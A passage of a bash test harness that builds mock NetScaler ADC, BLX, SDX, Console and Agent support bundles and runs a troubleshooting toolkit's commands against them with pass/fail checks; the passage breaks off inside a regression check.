#!/usr/bin/env bash
# ==============================================================================
# NetScaler Modular Toolkit v3.0 - End-to-End 5-Layout Dry-Run Harness
# Usage: bash ns_dryrun_test.sh [path_to_load_toolkit.sh] [output_report_file]
# ==============================================================================
set -u

TARGET_LOADER="${1:-$HOME/.ns_toolkit/load_toolkit.sh}"
REPORT_FILE="${2:-/tmp/ns_dryrun_report.txt}"

if [ ! -r "$TARGET_LOADER" ]; then
    echo "[ERROR] Cannot read loader script: $TARGET_LOADER"
    exit 1
fi
TARGET_DIR="$(cd "$(dirname "$TARGET_LOADER")" 2>/dev/null && pwd)"

TMP_BASE=$(mktemp -d /tmp/ns_dryrun_v3.XXXXXX)
trap 'rm -rf "$TMP_BASE"' EXIT

MOCK_BIN="$TMP_BASE/bin"
FRIEND_HOME="$TMP_BASE/friend_home"
CASE_DIR="$TMP_BASE/upload/ftp/101999999"
mkdir -p "$MOCK_BIN" "$FRIEND_HOME" "$CASE_DIR"

# --- Mock 'show' stub (validates SDX CWD, Console rename guard, zero -gz/graphs) ---
cat << 'EOF' > "$MOCK_BIN/show"
#!/usr/bin/env bash
for a in "$@"; do
    if [ "$a" = "-gz" ] || [ "$a" = "gz" ] || [ "$a" = "--graph" ] || [ "$a" = "graph" ]; then
        echo "[MOCK_SHOW_ERROR] FORBIDDEN_GZ_OR_GRAPH_CALLED: $*"
        exit 99
    fi
done
b=$(basename "$PWD")
if [ "$1" = "--sdx" ] && [[ "$b" != Management_Service_* ]] && [[ "$b" != bug-report-* ]]; then
    echo "Please make sure to navigate to SDX MPS or bug-report Directory"
    exit 1
fi
echo "[MOCK_SHOW OK] CWD=$b | PYTHONWARNINGS=${PYTHONWARNINGS:-unset} | ARGS=$*"
exit 0
EOF
chmod +x "$MOCK_BIN/show"

# --- Mock 'nsconmsg' stub ---
cat << 'EOF' > "$MOCK_BIN/nsconmsg"
#!/usr/bin/env bash
echo "[MOCK_NSCONMSG] ARGS=$*"
exit 0
EOF
chmod +x "$MOCK_BIN/nsconmsg"

# --- Build All 5 Mock Bundle Layouts ---
# 1. ADC (MPX w/ .laslicinfo, quoted certs, nested cores, UNO, error_ns.conf, nitro.log, httperror-vpn.log)
ADC_DIR="$CASE_DIR/collector_P_10.10.1.10_24Dec2026_12_00"
mkdir -p "$ADC_DIR"/{nsconfig/license,nsconfig/partitions/App1,shell,var/log,var/nslog/newnslog,var/core/1,var/crash,var/nssynclog,offline_analysis,bigfoot_analysis}
cat << 'EOF' > "$ADC_DIR/nsconfig/ns.conf"
#NS14.1 Build 66.62
#Last modified by `save config`, Thu Dec 24 12:00:00 2026
set ns config -IPAddress 10.10.1.10 -netmask 255.255.255.0
add ns ip 10.10.1.11 255.255.255.0 -type SNIP
add server srv_web1 10.20.1.10
add service svc_web1 srv_web1 HTTP 80
add lb vserver vs_app SSL 10.10.1.50 443
bind lb vserver vs_app svc_web1
link ssl certKey "Womans Hospital Leaf" "Womans Hospital Intermediate 2"
bind ssl vserver vs_app -certkeyName "Womans Hospital Leaf"
EOF
cp "$ADC_DIR/nsconfig/ns.conf" "$ADC_DIR/shell/ns_running_config.conf"
echo "add server srv_unsaved 10.20.1.99" >> "$ADC_DIR/shell/ns_running_config.conf"
cp "$ADC_DIR/nsconfig/ns.conf" "$ADC_DIR/nsconfig/ns.conf.NS13.1-53.24"
echo "ERROR: invalid param on line 42" > "$ADC_DIR/nsconfig/error_ns.conf"
echo "callhome_enabled=YES" > "$ADC_DIR/nsconfig/.callhome.conf"
cat << 'EOF' > "$ADC_DIR/nsconfig/license/.laslicinfo"
{
  "customer": { "ccid": "testccid123", "orgid": "12345678" },
  "activation_info": [
    { "pem": "CNS_SPE_SERVER", "hostname": "ns-adc1", "lsbuild": "NS14.1-66.62", "activationtype": 1 }
  ]
}
EOF
touch "$ADC_DIR/nsconfig/license/adm_jwt" "$ADC_DIR/nsconfig/license/old.lic"
cat << 'EOF' > "$ADC_DIR/shell/df-akin.out"
Filesystem   Size   Used  Avail Capacity  Mounted on
/dev/md0a    1.9G   1.1G   700M    61%    /
devfs        1.0K   1.0K     0B   100%    /dev
/dev/da0s1e   38G    10G    25G    28%    /var
EOF
printf "hw.physmem: 8589934592\nhw.ncpu: 4\n" > "$ADC_DIR/shell/sysctl-a.out"
echo "FreeBSD ns-adc1 11.4-RELEASE amd64" > "$ADC_DIR/shell/uname-a.out"
echo "12:00PM up 12 days, 4:10, 1 user" > "$ADC_DIR/shell/uptime.out"
echo "Thu Dec 24 12:00:00 CST 2026" > "$ADC_DIR/shell/date.out"
echo "root 100 0.0 0.5 NSPPE-00" > "$ADC_DIR/shell/ps-aluxHwr.out"
echo "default 10.10.1.1 UGS 0/1" > "$ADC_DIR/shell/netstat-rn.out"
echo "PSU1 | 0x01 | cr | Critical" > "$ADC_DIR/shell/ipmitool_sensor_list.out"
cat << 'EOF' > "$ADC_DIR/shell/showcmds.txt"
> show hardware
Platform: NSMPX-8900
> show ha node
Master State: Primary
> show ssl certKey
1) Name: Womans Hospital Leaf
   Status: Expired, Days to expiration: -10
> show ns license
License: Platinum
> show lb vserver
vs_app (10.10.1.50:443) - SSL Type: ADDRESS State: DOWN
EOF
cat << 'EOF' > "$ADC_DIR/var/log/ns.log"
Dec 24 12:00:01 <local0.info> 10.10.1.10 12/24/2026:18:00:01 GMT ns : APPFW_STARTURL BLOCKED
Dec 24 12:00:02 <local0.info> 10.10.1.10 12/24/2026:18:00:02 GMT ns : AAA LOGIN_FAILED User alice - Client_ip 192.0.2.5
Dec 24 12:00:03 <local0.info> 10.10.1.10 12/24/2026:18:00:03 GMT ns : SSLVPN STA ticket error
EOF
cp "$ADC_DIR/var/log/ns.log" "$ADC_DIR/var/log/ns.log.0"
gzip -c "$ADC_DIR/var/log/ns.log" > "$ADC_DIR/var/log/ns.log.0.gz"
echo 'Dec 24 12:00:04 ns httpd: [100] Netscaler_ip 10.10.1.10 - User admin - ADM_User nsroot - Remote_ip 10.10.1.40 - Method GET - Status "{ "errorcode": 2626, "message": "User does not exist", "severity": "ERROR" }"' > "$ADC_DIR/var/log/nitro.log"
echo "Dec 24 12:00:05 ns monitor svc_web1 DOWN" > "$ADC_DIR/var/log/notice.log"
echo "Dec 24 12:00:06 ns 503 Service Unavailable" > "$ADC_DIR/var/log/httperror-vpn.log"
echo "Dec 24 12:00:07 ns kernel: FreeBSD booting" > "$ADC_DIR/var/log/messages"
echo "Dec 24 12:00:08 callhome: 407 Proxy Authentication Required" > "$ADC_DIR/var/log/callhome.log"
echo "core" > "$ADC_DIR/var/core/1/NSPPE-00-123"
echo "Crash in ssl" > "$ADC_DIR/var/core/1/UNO_crash.txt"
echo "-rw-r--r-- 1 root wheel 10M Dec 24 11:55 NSPPE-00-123.gz" > "$ADC_DIR/var/core/directory_listing.txt"
echo "ha_state Primary" > "$ADC_DIR/offline_analysis/event_newnslog"
echo "Sync OK" > "$ADC_DIR/var/nssynclog/sync_batch_status.log"

# 2. BLX (Linux)
BLX_DIR="$CASE_DIR/collector_P_10.10.1.20_24Dec2026_12_00"
mkdir -p "$BLX_DIR"/{etc/blx,root/.blx,nsconfig/license,shell,var/log,var/nslog/newnslog}
cp "$ADC_DIR/nsconfig/ns.conf" "$BLX_DIR/nsconfig/ns.conf"
cp "$ADC_DIR/shell/ns_running_config.conf" "$BLX_DIR/shell/ns_running_config.conf"
printf "worker-processes: 2\ntotal-hugepage-mem: 4096\n" > "$BLX_DIR/etc/blx/blx.conf"
echo "dedicated" > "$BLX_DIR/root/.blx/blx-mode"
echo "Linux blx-node 5.14.0 x86_64 GNU/Linux" > "$BLX_DIR/shell/uname-a.out"
echo 'PRETTY_NAME="Red Hat Enterprise Linux 9.4"' > "$BLX_DIR/shell/os-release.out"
printf "Filesystem Size Used Avail Use%% Mounted on\n/dev/mapper/rhel-root\n  50G 15G 35G 30%% /\n" > "$BLX_DIR/shell/df-h.out"
printf "top - 12:00:00 up 5 days\nMiB Mem :   7950.0 total,   2100.0 free,   3800.0 used\n" > "$BLX_DIR/shell/top-b.out"
echo "root 200 0.0 1.0 blx-nsppe" > "$BLX_DIR/shell/ps-aux.out"
echo "Thu Dec 24 12:00:00 UTC 2026" > "$BLX_DIR/shell/date.out"
echo "Dec 24 11:00:00 blx-boot: started cleanly" > "$BLX_DIR/var/log/blx-boot.log"

# 3. SDX (SVM + Dom0)
SDX_DIR="$CASE_DIR/SDX_10.10.1.30_24Dec2026_12_00_00"
SDX_SVM="$SDX_DIR/SDX/Management_Service_10.10.1.30__24Dec2026_12_00_00"
SDX_DOM0="$SDX_DIR/bug-report-20261224120000"
mkdir -p "$SDX_SVM"/{etc,mps,mpsconfig/.lmp,shell,var/log,var/mps/log,var/mps/mpsdb,var/mps/system_health,var/nslog}
mkdir -p "$SDX_DOM0"/{etc,var/log/openvswitch}
echo "initsvm complete" > "$SDX_SVM/var/mps/log/initsvm.log"
printf "id,edition,version_long,build_number,bios_version,xen_mgmt_ip_address,is_xen_reachable\n1,SDX,XS8.2,1234,2.10,169.254.0.1,true\n" > "$SDX_SVM/var/mps/mpsdb/xen.csv"
echo "PRODUCT_VERSION='8.2.0'" > "$SDX_DOM0/etc/sdx-inventory"
echo "md0 : active raid1 sda1[0] sdb1[1]" > "$SDX_DOM0/mdstat.out"
printf "Wed Dec 24 12:00:00 UTC 2026\n<iovirt><vf><device>eth2</device></vf></iovirt>\n" > "$SDX_SVM/var/mps/system_health/show_summary.txt"
cp "$ADC_DIR/shell/df-akin.out" "$SDX_SVM/shell/df-akin.out"
echo "Thu Dec 24 18:00:00 UTC 2026" > "$SDX_SVM/shell/date.out"
echo "root 300 0.0 0.5 mps_control" > "$SDX_SVM/shell/ps-aluxwr.out"

# 4. Console (ADM) + 3 Siblings
ADM_DIR="$CASE_DIR/NetScaler_Console_10.10.1.40_14.1_24Dec2026.mps"
mkdir -p "$ADM_DIR"/{etc,mps,mpsconfig/.lmp,shell,var/log,var/mps/log,var/mps/mpsdb,var/mps/nstelemetry,var/mps/system_health,var/sdc/log}
mkdir -p "$CASE_DIR/NetScaler_Console_10.10.1.40_14.1_24Dec2026.provisioning/var/provisioning/log"
mkdir -p "$CASE_DIR/NetScaler_Console_10.10.1.40_14.1_24Dec2026.stylebooks/var/stylebooks/log"
echo "14.1-66.62" > "$ADM_DIR/mps/version.conf"
echo "-- schema dump" > "$ADM_DIR/var/mps/adm_db_schema_dump.sql"
echo "1.0.0" > "$ADM_DIR/var/mps/nstelemetry/version.conf"
echo "tok123" > "$ADM_DIR/var/mps/nstelemetry/telemetry_execution_token.txt"
printf "id,state\n1,Primary\n" > "$ADM_DIR/var/mps/mpsdb/ha_info.csv"
printf "ip,ver\n10.10.1.10,NS13.1-49.15\n" > "$ADM_DIR/var/mps/mpsdb/ns.csv"
echo "Dec 24 18:00:00 ERROR CVE-2025-9999 check failed for 10.10.1.10" > "$ADM_DIR/var/mps/log/cve_version_check.log"
echo "Dec 24 18:00:00 ERROR upload failed: 407 Proxy Authentication Required" > "$ADM_DIR/var/mps/log/nstelemetry.log"
echo "Dec 24 18:00:00 FATAL remaining connection slots reserved" > "$ADM_DIR/var/mps/log/pgxl_node_client.py.log"
echo "Dec 24 18:00:00 ERROR NITRO 401 unauthorized for 10.10.1.10" > "$ADM_DIR/var/mps/log/mps_inventory.log"
cp "$ADC_DIR/shell/df-akin.out" "$ADM_DIR/shell/df-akin.out"
echo "Thu Dec 24 18:00:00 UTC 2026" > "$ADM_DIR/shell/date.out"
echo "root 400 0.0 0.5 postgres" > "$ADM_DIR/shell/ps-aluxwr.out"

# 5. Console Agent
AGT_DIR="$CASE_DIR/NetScaler_ADM_Agent_cloud_10.10.1.50_24Dec2026_12_00_00"
mkdir -p "$AGT_DIR"/{etc,mps,mpsconfig/.lmp,shell,var/log,var/mps/log,var/mps/mpsdb,var/mps/nstelemetry,var/sdc/log}
echo "14.1-66.62" > "$AGT_DIR/mps/version.conf"
touch "$AGT_DIR/mpsconfig/.lmp/agent"
echo "1.0.0" > "$AGT_DIR/var/mps/nstelemetry/version.conf"
for n in 1 2 3 4 5; do
    echo "2026-12-24T18:00:0${n}.000Z [Error] [Main] trace-id=aaa000${n} span-id=bbb000${n} AgentMsgRouterClient::send: Message Router URL is empty" >> "$AGT_DIR/var/mps/log/mps_cloudagent.log"
done
echo "2026-12-24 18:00:10,000 [ERROR] [MainProcess] 2942: Exception in mgmt-monit health check" > "$AGT_DIR/var/sdc/log/sdc.log"
echo "2026-12-24 18:00:11 ERROR telemetry proxy timeout" > "$AGT_DIR/var/mps/log/nstelemetry.log"
cp "$ADC_DIR/shell/df-akin.out" "$AGT_DIR/shell/df-akin.out"
echo "Thu Dec 24 18:00:05 UTC 2026" > "$AGT_DIR/shell/date.out"
echo "root 500 0.0 0.5 mps_cloudagent" > "$AGT_DIR/shell/ps-aluxwr.out"

PASS=0
FAIL=0
SKIP=0

{
    echo "================================================================================"
    echo "NETSCALER MODULAR TOOLKIT v3.0 -- END-TO-END DRY-RUN REPORT"
    echo "Loader Script : $TARGET_LOADER"
    echo "Toolkit Dir   : $TARGET_DIR"
    echo "Generated At  : $(date)"
    echo "================================================================================"

    echo -e "\n=== [PHASE 0: STATIC HYGIENE GATES (ALL MODULES)] ==="
    for f in "$TARGET_DIR/load_toolkit.sh" "$TARGET_DIR"/[0-9][0-9]_*.sh; do
        [ -f "$f" ] || continue
        fn="${f##*/}"
        if grep -q $'\r' "$f"; then
            echo "[FAIL] CRLF (\\r) found in $fn"
            FAIL=$((FAIL + 1))
        elif grep -qE '\\[[:space:]]+$' "$f"; then
            echo "[FAIL] Trailing space after backslash in $fn"
            FAIL=$((FAIL + 1))
        elif [ "$fn" != "load_toolkit.sh" ] && grep -qE 'mktemp[[:space:]].*XXXXXX\.' "$f"; then
            echo "[FAIL] FreeBSD-incompatible mktemp suffix (XXXXXX.) found in $fn"
            FAIL=$((FAIL + 1))
        elif ! bash -n "$f" 2>&1; then
            echo "[FAIL] bash -n failed for $fn"
            FAIL=$((FAIL + 1))
        else
            echo "[PASS] Static hygiene OK: $fn"
            PASS=$((PASS + 1))
        fi
    done

    export PATH="$MOCK_BIN:$PATH"
    export HOME="$FRIEND_HOME"
    export _NS_REC_ACTIVE=1

    run_case() {
        local label="$1"
        local workdir="$2"
        local cmd="$3"
        local expect="${4:-}"
        local out rc
        out=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$workdir' || exit 91; type ${cmd%% *} >/dev/null 2>&1 || exit 88; $cmd" </dev/null 2>&1)
        rc=$?
        if [ "$rc" -eq 88 ]; then
            echo "[SKIP] [$label] $cmd (command not defined)"
            SKIP=$((SKIP + 1))
        elif echo "$out" | grep -qE "command not found|syntax error|FORBIDDEN_GZ_OR_GRAPH_CALLED"; then
            echo "[FAIL] [$label] $cmd (rc=$rc)"
            echo "$out" | head -n 15 | sed 's/^/       /'
            FAIL=$((FAIL + 1))
        elif [ -n "$expect" ] && ! echo "$out" | grep -qE "$expect"; then
            echo "[FAIL] [$label] $cmd (missing expected '$expect')"
            echo "$out" | head -n 15 | sed 's/^/       /'
            FAIL=$((FAIL + 1))
        else
            echo "[PASS] [$label] $cmd"
            PASS=$((PASS + 1))
        fi
    }

    echo -e "\n=== [PHASE 1: FRIEND-HOME LOADER, NSCHECK, HELP & REMOVALS] ==="
    run_case "LOADER" "$CASE_DIR" "nscheck" "\[PASS\]"
    run_case "HELP"   "$CASE_DIR" "nsusage" "RECOMMENDED CASE WORKFLOW"
    run_case "HELP"   "$CASE_DIR" "nsusage workflow" "06_session_rec.txt"
    run_case "HELP"   "$CASE_DIR" "lcsh" "show hardware"
    if bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; type nstriage_save >/dev/null 2>&1" </dev/null 2>/dev/null; then
        echo "[FAIL] [REMOVED] nstriage_save still defined!"
        FAIL=$((FAIL + 1))
    else
        echo "[PASS] [REMOVED] nstriage_save cleanly absent"
        PASS=$((PASS + 1))
    fi

    echo -e "\n=== [PHASE 2: 5-WAY DETECTION MATRIX] ==="
    run_case "DETECT" "$ADC_DIR"  "_ns_detect_type '$ADC_DIR'"  "^ADC$"
    run_case "DETECT" "$BLX_DIR"  "_ns_detect_type '$BLX_DIR'"  "^BLX$"
    run_case "DETECT" "$SDX_DIR"  "_ns_detect_type '$SDX_DIR'"  "^SDX$"
    run_case "DETECT" "$ADM_DIR"  "_ns_detect_type '$ADM_DIR'"  "^ADM$"
    run_case "DETECT" "$AGT_DIR"  "_ns_detect_type '$AGT_DIR'"  "^ADM_AGENT$"

    echo -e "\n=== [PHASE 3: ADC COMMANDS] ==="
    for c in "nsctx" "sysinfo" "nsips" "nsips -v" "nsips -s" "nsips -w vs_app" "nslist" "nscerts" "nscerts -e" "nscerts -b" "nsha" "nslic" "nsdiff -q" "nsdiff -f" "nssec" "nsps" "nsroute" "nscrashes" "nsboot" "nsnotice" "nswaf" "nsauth" "nsvpn" "nshttp" "nsapi" "nsoffline" "nstime 'Dec 24'" "allnewnslog event" "mpstelem" "nstriage -q" "nsshow -f --noprompt" "nsdeep -q"; do
        run_case "ADC" "$ADC_DIR" "$c"
    done

    echo -e "\n=== [PHASE 4: BLX COMMANDS] ==="
    for c in "nsctx" "sysinfo" "nsboot" "nstriage -q" "nsdeep -q"; do
        run_case "BLX" "$BLX_DIR" "$c"
    done

    echo -e "\n=== [PHASE 5: SDX COMMANDS] ==="
    for c in "nsctx" "sysinfo" "mpshealth" "mpslic" "nsshow -f --noprompt" "nstriage -q" "nsdeep -q"; do
        run_case "SDX" "$SDX_DIR" "$c"
    done

    echo -e "\n=== [PHASE 6: CONSOLE (ADM) COMMANDS] ==="
    for c in "nsctx" "sysinfo" "mpshealth" "mpsdb" "mpslic" "mpsinv" "mpstelem" "mpscve" "mpslg ERROR" "nsshow -f --noprompt" "nstriage -q" "nsdeep -q"; do
        run_case "ADM" "$ADM_DIR" "$c"
    done

    echo -e "\n=== [PHASE 7: CONSOLE AGENT COMMANDS] ==="
    for c in "nsctx" "sysinfo" "mpshealth" "mpsagent" "mpstelem" "mpslg Error" "nsshow -f --noprompt" "nstriage -q" "nsdeep -q"; do
        run_case "AGENT" "$AGT_DIR" "$c"
    done

    echo -e "\n=== [PHASE 8: CASE-ROOT MULTI-BUNDLE NSDEEP + NSMATCH + READ-ONLY] ==="
    run_case "CASE-ROOT" "$CASE_DIR" "nsmatch -s" "Cross-bundle correlation saved"
    run_case "CASE-ROOT" "$CASE_DIR" "nsdeep -a -q -t 'Dec 24 12:00'" "nsdeep processed 5 bundle"

    if [ -f "$ADC_DIR/var/log/ns.log.0.gz" ]; then
        echo "[PASS] [READ-ONLY] Customer .gz archive completely untouched."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [READ-ONLY] Customer .gz archive missing!"
        FAIL=$((FAIL + 1))
    fi

    if grep -rn $'\033\[' "$CASE_DIR/101999999_triage" >/dev/null 2>&1; then
        echo "[FAIL] [ANSI-CLEAN] ANSI escape codes leaked into saved triage files!"
        FAIL=$((FAIL + 1))
    else
        echo "[PASS] [ANSI-CLEAN] Zero ANSI escape codes in all saved WinSCP triage files."
        PASS=$((PASS + 1))
    fi

    echo -e "\n=== [PHASE 9: ADVERSARIAL NEGATIVE & REGRESSION ASSERTIONS] ==="
    ADV_DIR="$TMP_BASE/customer_alpha"
    mkdir -p "$ADV_DIR"

    H_MPX="$ADV_DIR/collector_P_10.20.1.10_25Dec2026_10_00"
    mkdir -p "$H_MPX"/{nsconfig,shell,var/log,var/nslog}
    printf "#NS14.1 Build 66.62\nset ns config -IPAddress 10.20.1.10 -netmask 255.255.255.0\nset ssl vserver vs1 -tls12 ENABLED\n" > "$H_MPX/nsconfig/ns.conf"
    printf "#NS14.1 Build 66.62\nset ns config -IPAddress 10.20.1.10 -netmask 255.255.255.0\nset ssl vserver vs1 -tls12 DISABLED -ssl3 ENABLED\n" > "$H_MPX/shell/ns_running_config.conf"
    cat << 'EOF' > "$H_MPX/shell/ipmitool_sensor_list.out"
CPU_Current      | 12.500     | Amps       | ok    | na | na | na | na | na | na
Fan_Control_1    | 6500.000   | RPM        | ok    | na | na | na | na | na | na
Inlet_Temp       | 24.000     | degrees C  | ok    | na | na | na | na | na | na
PSU1_Status      | 0x01       | discrete   | 0x0100| na | na | na | na | na | na
EOF
    cat << 'EOF' > "$H_MPX/shell/showcmds.txt"
exec: show ns info
    Last Config Changed Time: Fri Dec 25 10:05:00 2026
    Last Config Saved Time: Fri Dec 25 09:00:00 2026
    Local time: Fri Dec 25 10:10:00 CST 2026
exec: show ssl certKey
1)  Name: Healthy_Unindented_Done_Cert
    Status: Valid, Days to expiration: 180
Done
exec: show some other command
    Status: Expired, Days to expiration: -99
EOF
    printf "Dec 25 09:00:00 ns APPFW_STARTURL BLOCKED\n" > "$H_MPX/var/log/ns.log.0"
    printf "Dec 25 10:00:00 ns APPFW_STARTURL BLOCKED\n" > "$H_MPX/var/log/ns.log"

    H_SDX="$ADV_DIR/SDX_10.20.1.30_25Dec2026_10_00_00"
    H_SVM="$H_SDX/SDX/Management_Service_10.20.1.30__25Dec2026_10_00_00"
    mkdir -p "$H_SVM"/{shell,var/mps/log,var/mps/mpsdb,var/mps/system_health,var/log}
    echo "ok" > "$H_SVM/var/mps/log/initsvm.log"
    printf "id,edition,version_long,build_number,is_xen_security_supported,is_xen_reachable\n1,SDX,XS8.2,1234,false,true\n" > "$H_SVM/var/mps/mpsdb/xen.csv"
    printf "id,error_count,is_failed,status\n1,0,false,OK\n" > "$H_SVM/var/mps/mpsdb/xen_health_disk.csv"
    printf "Fan_Control | 6000 | RPM | ok\nDiscrete_Power | 0x01 | discrete | ok\n" > "$H_SVM/var/mps/system_health/ipmi_sensor_list.txt"
    echo "Fri Dec 25 10:00:00 UTC 2026" > "$H_SVM/shell/date.out"

    H_AGT="$ADV_DIR/NetScaler_ADM_Agent_cloud_10.20.1.50_25Dec2026_10_00_00"
    mkdir -p "$H_AGT"/{mps,mpsconfig/.lmp,shell,var/mps/log,var/sdc/log}
    echo "14.1" > "$H_AGT/mps/version.conf"
    touch "$H_AGT/mpsconfig/.lmp/agent"
    echo "2026-12-25T16:10:00Z [Error] [Main] trace-id=111 span-id=222 AgentMsgRouterClient::send: Message Router URL is empty" > "$H_AGT/var/mps/log/mps_cloudagent.log"
    echo "2026-12-25 16:00:00 ERROR python rotated log hit" | gzip -c > "$H_AGT/var/mps/log/console_tlmy_download.py.log.1.gz"
    echo "2026-12-25 16:05:00 ERROR appflow decoder drop" > "$H_AGT/var/mps/log/mps_afdecoder.log"

    H_ADM="$ADV_DIR/NetScaler_Console_10.20.1.40_14.1_25Dec2026.mps"
    mkdir -p "$H_ADM"/{mps,shell,var/mps/log,var/mps/mpsdb}
    echo "14.1" > "$H_ADM/mps/version.conf"
    echo "-- sql" > "$H_ADM/var/mps/adm_db_schema_dump.sql"
    echo "2026-10-05 00:00:01 FATAL remaining connection slots reserved" | gzip -c > "$H_ADM/var/mps/log/postgresql-2026-10-05_000000.log.gz"
    echo "2026-09-27 17:41:00 ERROR CVE-2025-7777 upgrade check failed" > "$H_ADM/var/mps/log/cve_upgrade.log.2026-09-27_17-41"
    echo "Fri Dec 25 16:00:00 UTC 2026" > "$H_ADM/shell/date.out"

    H_BLX="$ADV_DIR/collector_P_10.20.1.20_25Dec2026_10_00"
    mkdir -p "$H_BLX"/{etc/blx,nsconfig,shell,var/log}
    echo "worker-processes: 2" > "$H_BLX/etc/blx/blx.conf"
    echo "#BLX14.1 Build 66.62" > "$H_BLX/nsconfig/ns.conf"
    printf "KiB Mem :  2097152 total,   500000 free,  1597152 used\n" > "$H_BLX/shell/top-b.out"
    echo "Fri Dec 25 10:00:00 UTC 2026" > "$H_BLX/shell/date.out"

    SP_ADM="$TMP_BASE/Case With Spaces/Console Bundle"
    mkdir -p "$SP_ADM"/{mps,var/mps/log,var/mps/mpsdb}
    echo "14.1" > "$SP_ADM/mps/version.conf"
    echo "console" > "$SP_ADM/var/mps/log/admsysinfo_console.log"
    printf "ip\n10.1.1.1\n" > "$SP_ADM/var/mps/mpsdb/ns.csv"

    out_hmpx=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$H_MPX' && nstriage -q" </dev/null 2>&1)
    if echo "$out_hmpx" | grep -q "MPX Hardware / IPMI / PSU / SMART anomaly"; then
        echo "[FAIL] [ADV-MPX-IPMI] Healthy MPX triggered false [CRITICAL] IPMI alert!"
        FAIL=$((FAIL + 1))
    else
        echo "[PASS] [ADV-MPX-IPMI] Healthy MPX IPMI sensors produced zero false alerts."
        PASS=$((PASS + 1))
    fi

    out_hsdx=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$H_SDX' && nstriage -q" </dev/null 2>&1)
    if echo "$out_hsdx" | grep -qE "is_xen_reachable=false|xen_health_\*\.csv degraded|SDX IPMI hardware sensor"; then
        echo "[FAIL] [ADV-SDX-HEALTHY] Healthy SDX triggered false [CRITICAL] alert!"
        FAIL=$((FAIL + 1))
    else
        echo "[PASS] [ADV-SDX-HEALTHY] Healthy SDX (xen.csv, xen_health, IPMI) produced zero false alerts."
        PASS=$((PASS + 1))
    fi

    bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$H_MPX' && nsdiff -q >/dev/null" </dev/null 2>/dev/null
    if [ $? -eq 2 ]; then
        echo "[PASS] [ADV-NSDIFF-PARAM] nsdiff -q flagged real unsaved parameter change (rc=2)."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-NSDIFF-PARAM] nsdiff -q missed real unsaved parameter change!"
        FAIL=$((FAIL + 1))
    fi

    out_cert=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$H_MPX' && nscerts" </dev/null 2>&1)
    if echo "$out_cert" | grep -q "\[EXPIRED\]"; then
        echo "[FAIL] [ADV-NSCERTS-DONE] nscerts bled past unindented Done into later section!"
        FAIL=$((FAIL + 1))
    else
        echo "[PASS] [ADV-NSCERTS-DONE] nscerts stopped cleanly at unindented Done."
        PASS=$((PASS + 1))
    fi

    out_tz=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$H_MPX' && nsctx >/dev/null && cd '$ADV_DIR' && nsmatch" </dev/null 2>&1)
    if echo "$out_tz" | grep -A 1 "NetScaler_ADM_Agent_cloud_10.20.1.50" | grep -q "showcmds.txt"; then
        echo "[FAIL] [ADV-NSMATCH-TZ] ADC showcmds.txt TZ leaked onto Agent bundle!"
        FAIL=$((FAIL + 1))
    else
        echo "[PASS] [ADV-NSMATCH-TZ] Agent TZ cleanly isolated from ADC _NS_SHOWCMDS."
        PASS=$((PASS + 1))
    fi

    sp_type=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; _ns_detect_type '$SP_ADM'" </dev/null 2>/dev/null | tail -n 1)
    if [ "$sp_type" = "ADM" ]; then
        echo "[PASS] [ADV-SPACES-GLOB] Path with spaces detected cleanly as ADM."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-SPACES-GLOB] Path with spaces misclassified as '$sp_type' (expected ADM)!"
        FAIL=$((FAIL + 1))
    fi

    out_blx=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$H_BLX' && nstriage -q" </dev/null 2>&1)
    if echo "$out_blx" | grep -q "Low BLX Linux host RAM (2048 MiB)"; then
        echo "[PASS] [ADV-BLX-KIB] BLX KiB Mem (2097152 KiB -> 2048 MiB) flagged low RAM."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-BLX-KIB] BLX KiB Mem low-RAM check failed!"
        FAIL=$((FAIL + 1))
    fi

    bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$ADV_DIR' && nsdeep -a -q" </dev/null >/dev/null 2>&1
    if [ -f "$ADV_DIR/customer_alpha_triage/customer_alpha_00_cross_bundle_match.txt" ] && [ -d "$ADV_DIR/customer_alpha_triage/Console-10.20.1.40-25Dec2026" ] && [ -d "$ADV_DIR/customer_alpha_triage/Agent-10.20.1.50-25Dec2026_10_00_00" ]; then
        echo "[PASS] [ADV-NONNUMERIC-ROUTE] Non-numeric case root routed all nodes + 00_cross_bundle_match.txt into customer_alpha_triage/."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-NONNUMERIC-ROUTE] Non-numeric case root scattered triage folders!"
        FAIL=$((FAIL + 1))
    fi

    adm_log04="$ADV_DIR/customer_alpha_triage/Console-10.20.1.40-25Dec2026/customer_alpha_Console-10.20.1.40-25Dec2026_04_recent_logs.txt"
    agt_log04="$ADV_DIR/customer_alpha_triage/Agent-10.20.1.50-25Dec2026_10_00_00/customer_alpha_Agent-10.20.1.50-25Dec2026_10_00_00_04_recent_logs.txt"
    mpx_log04="$ADV_DIR/customer_alpha_triage/P-10.20.1.10-25Dec2026_10_00/customer_alpha_P-10.20.1.10-25Dec2026_10_00_04_recent_logs.txt"
    if grep -q "remaining connection slots" "$adm_log04" 2>/dev/null && grep -q "CVE-2025-7777" "$adm_log04" 2>/dev/null && grep -q "python rotated log hit" "$agt_log04" 2>/dev/null && grep -q "appflow decoder drop" "$agt_log04" 2>/dev/null; then
        echo "[PASS] [ADV-DATED-PY-AF-LOGS] 04_recent_logs.txt captured dated postgres, cve_upgrade, .1.gz Python & AppFlow logs."
        PASS=$((PASS + 1))
    else
